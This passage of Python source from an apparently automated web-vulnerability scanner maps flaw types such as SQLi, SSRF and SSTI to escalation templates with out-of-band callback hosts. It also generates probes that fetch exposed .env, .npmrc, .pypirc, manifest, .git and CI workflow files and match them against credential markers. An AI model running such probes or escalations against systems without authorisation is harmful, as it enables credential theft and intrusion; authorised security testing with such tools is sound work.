        ],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
    },
]

# ---------------------------------------------------------------------------
# Master registry — vuln type to escalation list
# ---------------------------------------------------------------------------
_ESCALATION_REGISTRY: Dict[str, List[Dict[str, Any]]] = {
    "sqli": _SQLI_ESCALATIONS,
    "sql_injection": _SQLI_ESCALATIONS,
    "xss": _XSS_ESCALATIONS,
    "cross_site_scripting": _XSS_ESCALATIONS,
    "idor": _IDOR_ESCALATIONS,
    "insecure_direct_object_reference": _IDOR_ESCALATIONS,
    "ssrf": _SSRF_ESCALATIONS,
    "server_side_request_forgery": _SSRF_ESCALATIONS,
    "auth_bypass": _AUTH_BYPASS_ESCALATIONS,
    "authentication_bypass": _AUTH_BYPASS_ESCALATIONS,
    "jwt": _JWT_ESCALATIONS,
    "jwt_vulnerability": _JWT_ESCALATIONS,
    "ssti": _SSTI_ESCALATIONS,
    "server_side_template_injection": _SSTI_ESCALATIONS,
    "open_redirect": _OPEN_REDIRECT_ESCALATIONS,
    "race_condition": _RACE_CONDITION_ESCALATIONS,
    "deserialization": _DESERIALIZATION_ESCALATIONS,
    "insecure_deserialization": _DESERIALIZATION_ESCALATIONS,
    "supply_chain": _SUPPLY_CHAIN_ESCALATIONS,
}


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------
def get_escalation_hypotheses(
    vuln_type: str,
    finding_data: dict,
    oob_url: str = "",
) -> List[Dict[str, Any]]:
    """Return 3-9 escalation hypotheses for a confirmed vuln type.

    Each hypothesis is a fully-formed dict ready for dispatch to a hypothesis
    worker. Placeholders ({base_url}, {endpoint}, {oob_url}) are resolved
    from *finding_data*.

    Args:
        vuln_type: Vulnerability type key (e.g. "sqli", "xss", "idor").
        finding_data: Dict with keys: title, endpoint, payload_used,
            response_snippet. Used to fill path/payload templates.
        oob_url: Interactsh or similar OOB callback hostname (no scheme).

    Returns:
        List of escalation hypothesis dicts. Empty list if the vuln type
        is not recognized or escalation spawning is disabled.
    """
    if not ESCALATION_SPAWNING_ENABLED:
        logger.debug(
            "Escalation spawning disabled — skipping for vuln_type=%s",
            vuln_type,
        )
        return []

    normalized = vuln_type.lower().strip().replace("-", "_").replace(" ", "_")
    templates = _ESCALATION_REGISTRY.get(normalized)
    if not templates:
        logger.warning(
            "No escalation templates for vuln_type=%r (normalized=%r)",
            vuln_type,
            normalized,
        )
        return []

    endpoint = finding_data.get("endpoint", "")
    base_url = _extract_base_url(endpoint) if endpoint else ""
    oob = oob_url or "CHANGEME.oob.example.com"

    hypotheses: List[Dict[str, Any]] = []
    for tmpl in templates:
        hyp = _render_template(tmpl, base_url=base_url, endpoint=endpoint, oob_url=oob)
        hyp["source_finding"] = {
            "title": finding_data.get("title", ""),
            "endpoint": endpoint,
            "payload_used": finding_data.get("payload_used", ""),
        }
        hyp["priority"] = "ESCALATION"
        hypotheses.append(hyp)

    logger.info(
        "Generated %d escalation hypotheses for vuln_type=%s endpoint=%s",
        len(hypotheses),
        vuln_type,
        endpoint,
    )
    return hypotheses


def get_supply_chain_base_hypotheses(
    target_url: str,
    tech_stack: dict,
) -> List[Dict[str, Any]]:
    """Return 10-15 supply chain hypotheses for inclusion in every run.

    These are target-agnostic checks that should run regardless of whether
    a specific supply-chain vuln has been found. They probe for dependency
    confusion, known CVEs, and CI/CD misconfigurations.

    Args:
        target_url: The root URL of the target application.
        tech_stack: Dict of detected technologies, e.g.
            {"frontend": "react", "backend": "django", "language": "python",
             "package_manager": "npm", "ci": "github_actions"}.

    Returns:
        List of hypothesis dicts ready for dispatch.
    """
    parsed = urlparse(target_url)
    base_url = f"{parsed.scheme}://{parsed.netloc}" if parsed.scheme else target_url

    pm = tech_stack.get("package_manager", "").lower()
    lang = tech_stack.get("language", "").lower()
    ci = tech_stack.get("ci", "").lower()
    frameworks = [
        v.lower()
        for k, v in tech_stack.items()
        if k in ("frontend", "backend", "framework") and v
    ]

    hypotheses: List[Dict[str, Any]] = []

    # -- Manifest file discovery --
    _MANIFEST_PATHS = [
        ("package.json", "npm/yarn", ["dependencies", "devDependencies"]),
        ("package-lock.json", "npm", ["lockfileVersion", "dependencies"]),
        ("yarn.lock", "yarn", ["resolved"]),
        ("requirements.txt", "pip", ["=="]),
        ("Pipfile.lock", "pipenv", ["_meta", "default"]),
        ("poetry.lock", "poetry", ["[metadata]", "name ="]),
        ("Gemfile.lock", "bundler", ["GEM", "BUNDLED"]),
        ("go.sum", "go", ["h1:"]),
        ("composer.lock", "composer", ["packages", "content-hash"]),
        ("pom.xml", "maven", ["<dependency>", "<groupId>"]),
        ("build.gradle", "gradle", ["implementation", "compile"]),
    ]

    for manifest, pm_name, indicators in _MANIFEST_PATHS:
        hypotheses.append({
            "title": f"Supply Chain — Discover {manifest}",
            "description": (
                f"Attempt to fetch /{manifest} from the web root. Exposed "
                f"manifest files reveal dependency names and versions for "
                f"{pm_name}-based attacks."
            ),
            "http_method": "GET",
            "path_template": f"{base_url}/{manifest}",
            "payload": f"fetch_{manifest}",
            "success_indicators": indicators,
            "severity_if_confirmed": "medium",
            "escalation_type": ESCALATION_DATA_EXFIL,
            "priority": "SUPPLY_CHAIN_BASE",
            "source_finding": {"target_url": target_url},
        })

    # -- .npmrc / .pypirc credential leakage --
    for rc_file in [".npmrc", ".pypirc", ".env", ".env.production"]:
        hypotheses.append({
            "title": f"Supply Chain — Leaked {rc_file}",
            "description": (
                f"Check if {rc_file} is accessible from the web root. "
                f"May contain registry auth tokens or credentials."
            ),
            "http_method": "GET",
            "path_template": f"{base_url}/{rc_file}",
            "payload": f"fetch_{rc_file}",
            "success_indicators": [
                "//registry.", "_authToken", "token", "password",
                "NPM_TOKEN", "PYPI_TOKEN",
            ],
            "severity_if_confirmed": "critical",
            "escalation_type": ESCALATION_DATA_EXFIL,
            "priority": "SUPPLY_CHAIN_BASE",
            "source_finding": {"target_url": target_url},
        })

    # -- GitHub Actions workflow analysis --
    if ci in ("github_actions", "github", "") or True:  # always check
        for workflow_name in [
            "ci.yml", "cd.yml", "build.yml", "deploy.yml",
            "release.yml", "test.yml", "main.yml",
        ]:
            hypotheses.append({
                "title": f"Supply Chain — Analyze .github/workflows/{workflow_name}",
                "description": (
                    f"Fetch and analyze {workflow_name} for secret exfiltration "
                    f"vectors: pull_request_target, workflow_run artifact access, "
                    f"secrets in echo statements."
                ),
                "http_method": "GET",
                "path_template": (
                    f"{base_url}/.github/workflows/{workflow_name}"
                ),
                "payload": "analyze_workflow_yaml",
                "success_indicators": [
                    "pull_request_target", "secrets.", "workflow_run",
                    "GITHUB_TOKEN", "echo ${{",
                ],
                "severity_if_confirmed": "high",
                "escalation_type": ESCALATION_DATA_EXFIL,
                "priority": "SUPPLY_CHAIN_BASE",
                "source_finding": {"target_url": target_url},
            })

    # -- Source map detection --
    hypotheses.append({
        "title": "Supply Chain — JavaScript source map exposure",
        "description": (
            "Check for exposed .js.map files that reveal original source "
            "code, internal paths, and potentially embedded secrets."
        ),
        "http_method": "GET",
        "path_template": f"{base_url}/main.js.map",
        "payload": "check_sourcemap_exposure",
        "success_indicators": [
            "\"sources\":", "\"sourcesContent\":", "webpack://",
            "node_modules",
        ],
        "severity_if_confirmed": "medium",
        "escalation_type": ESCALATION_DATA_EXFIL,
        "priority": "SUPPLY_CHAIN_BASE",
        "source_finding": {"target_url": target_url},
    })

    # -- .git exposure --
    hypotheses.append({
        "title": "Supply Chain — Git repository exposure",
        "description": (
            "Check for exposed .git directory which reveals full source "
            "code history, secrets in commits, and internal infrastructure."
        ),
        "http_method": "GET",
        "path_template": f"{base_url}/.git/HEAD",
        "payload": "check_git_exposure",
        "success_indicators": ["ref: refs/heads/"],
        "severity_if_confirmed": "high",
        "escalation_type": ESCALATION_DATA_EXFIL,
        "priority": "SUPPLY_CHAIN_BASE",
        "source_finding": {"target_url": target_url},
    })

    logger.info(
        "Generated %d supply chain base hypotheses for %s (tech_stack=%s)",
        len(hypotheses),
        target_url,
        list(tech_stack.keys()),
    )
    return hypotheses


# ---------------------------------------------------------------------------
# Internal helpers
# ---------------------------------------------------------------------------
def _extract_base_url(endpoint: str) -> str:
    """Extract scheme + netloc from an endpoint URL."""
    parsed = urlparse(endpoint)
    if parsed.scheme and parsed.netloc:
        return f"{parsed.scheme}://{parsed.netloc}"
    return ""


def _render_template(
    template: Dict[str, Any],
    base_url: str,
    endpoint: str,
    oob_url: str,
) -> Dict[str, Any]:
    """Deep-copy a template and resolve all placeholders."""
    rendered: Dict[str, Any] = {}
    for key, value in template.items():
        if isinstance(value, str):
            rendered[key] = (
                value.replace("{base_url}", base_url)
                .replace("{endpoint}", endpoint)
                .replace("{oob_url}", oob_url)
            )
        elif isinstance(value, list):
            rendered[key] = list(value)  # shallow copy of indicator lists
        else:
            rendered[key] = value
    return rendered
